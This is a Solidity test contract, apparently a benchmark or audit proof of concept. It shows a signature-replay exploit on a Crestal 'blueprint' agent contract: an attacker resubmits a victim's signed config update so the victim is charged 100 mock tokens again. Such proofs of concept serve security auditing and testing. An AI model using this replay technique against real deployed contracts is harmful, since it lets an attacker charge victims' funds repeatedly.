// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_420_L10_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address constant ATTACKER = address(0xBEEF);
    bytes32 constant PID = keccak256("replay-project");
    string constant CFG = "updatedConfig";
    string constant SERVER = "https://server";
    string constant SIG_DOMAIN = "app.crestal.network";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        address victim = vm.addr(VICTIM_PK);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private returns (bytes32 requestID) {
        vm.prank(vm.addr(VICTIM_PK));
        requestID = blueprint.createAgentWithToken(PID, "proposal", workerAddress, SERVER, address(mockToken));
    }

    function _victimUpdate(bytes32 requestID) private returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, CFG, SIG_DOMAIN);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
        vm.prank(vm.addr(VICTIM_PK));
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), PID, requestID, CFG, sig);
    }

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        bytes32 requestID = _createAgent();
        bytes memory sig = _victimUpdate(requestID);

        uint256 balBefore = mockToken.balanceOf(victim);
        vm.prank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), PID, requestID, CFG, sig);
        uint256 balAfter = mockToken.balanceOf(victim);

        assertEq(balBefore - balAfter, 100e18, "victim was not charged again");
    }
}
